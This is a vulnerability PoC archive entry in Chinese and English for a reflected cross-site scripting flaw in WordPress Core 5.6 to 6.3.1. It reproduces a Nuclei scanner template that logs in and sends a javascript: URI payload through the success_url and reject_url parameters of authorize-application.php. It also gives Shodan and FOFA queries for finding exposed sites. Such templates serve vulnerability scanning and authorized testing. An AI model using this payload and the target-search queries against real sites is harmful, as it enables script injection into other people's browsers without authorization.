---
title: 'application-pass-xss: WordPress Core 5.6 and 6.3.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Core
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/application-pass-xss.yaml
biupoc_url: https://poc.biu.life/ti/NfCI8hMcpXbIaX69isll4hQBLf6mXqmvlTJp6LtFSs_YSmcIBTommmqzDN-wHO8J6p0P0DYwX68jKRHb5h9o0lg0dOK-FRGKWhfaCF0-gkgimCEuVIgw6gmXTTZRaijD
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-56-631-reflected-cross-site-scripting-via-application-password-requests
- https://wpscan.com/vulnerability/da1419cc-d821-42d6-b648-bdb3c70d91f2/
- https://www.cybersecurity-help.cz/vdb/SB2023101623
- https://security.snyk.io/package/composer/johnpbloch%2Fwordpress-core
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/application-pass-xss.yaml
---

# application-pass-xss: WordPress Core 5.6 and 6.3.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NfCI8hMcpXbIaX69isll4hQBLf6mXqmvlTJp6LtFSs_YSmcIBTommmqzDN-wHO8J6p0P0DYwX68jKRHb5h9o0lg0dOK-FRGKWhfaCF0-gkgimCEuVIgw6gmXTTZRaijD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Core
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Core is vulnerable to Reflected Cross-Site Scripting via the 'success_url' and 'reject_url' parameters when requesting application passwords in versions between 5.6 and 6.3.1 due to insufficient input sanitization and output escaping of pseudo protocol URIs.

## PoC

```yaml
id: application-pass-xss

info:
  name: WordPress Core 5.6 and 6.3.1 - Cross-Site Scripting
  author: nqdung2002
  severity: medium
  description: |
    WordPress Core is vulnerable to Reflected Cross-Site Scripting via the 'success_url' and 'reject_url' parameters when requesting application passwords in versions between 5.6 and 6.3.1 due to insufficient input sanitization and output escaping of pseudo protocol URIs.
  impact: |
    This makes it possible for unauthenticated attackers to inject arbitrary web scripts in pages that execute if they can successfully trick a user into performing an action such as clicking on a link and accepting or rejecting the application password.
  reference:
    - https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-56-631-reflected-cross-site-scripting-via-application-password-requests?asset_slug=wordpress
    - https://wpscan.com/vulnerability/da1419cc-d821-42d6-b648-bdb3c70d91f2/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 3
    vendor: wordpress
    product: wordpress
    framework: wordpress
    shodan-query:
      - cpe:"cpe:2.3:a:wordpress:wordpress"
      - http.component:"wordpress"
    fofa-query: body="oembed" && body="wp-"
  tags: wpscan,wp,wordpress,authenticated,xss,vuln

http:
  - raw:
      - |
        GET /wp-login.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "/wp-content/plugins")'
        internal: true

  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1

      - |
        GET /wp-admin/authorize-application.php?success_url=javascript%3Aalert%28document.domain%29&reject_url=javascript%3Aalert%28document.domain%29 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "javascript:alert(document.domain)")'
          - 'contains(content_type_2, "text/html")'
          - 'status_code_2 == 200'
        condition: and
# digest: 490a0046304402205b844712fdda59b126db23a6d6bda483b9e9ae504aaa5c4c0ced8dba79d221eb02200971cdfc5184c3337cdea2d37c2e44478c13e382015eb55bd37b12d47c73dfee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_application-pass-xss-wordpress-core-5-6-and-6-3-1-cross-site-scripting.yaml`](../../pocs/2025/2025_application-pass-xss-wordpress-core-5-6-and-6-3-1-cross-site-scripting.yaml)


## 参考链接

- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-56-631-reflected-cross-site-scripting-via-application-password-requests
- https://wpscan.com/vulnerability/da1419cc-d821-42d6-b648-bdb3c70d91f2/
- https://www.cybersecurity-help.cz/vdb/SB2023101623
- https://security.snyk.io/package/composer/johnpbloch%2Fwordpress-core
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/application-pass-xss.yaml
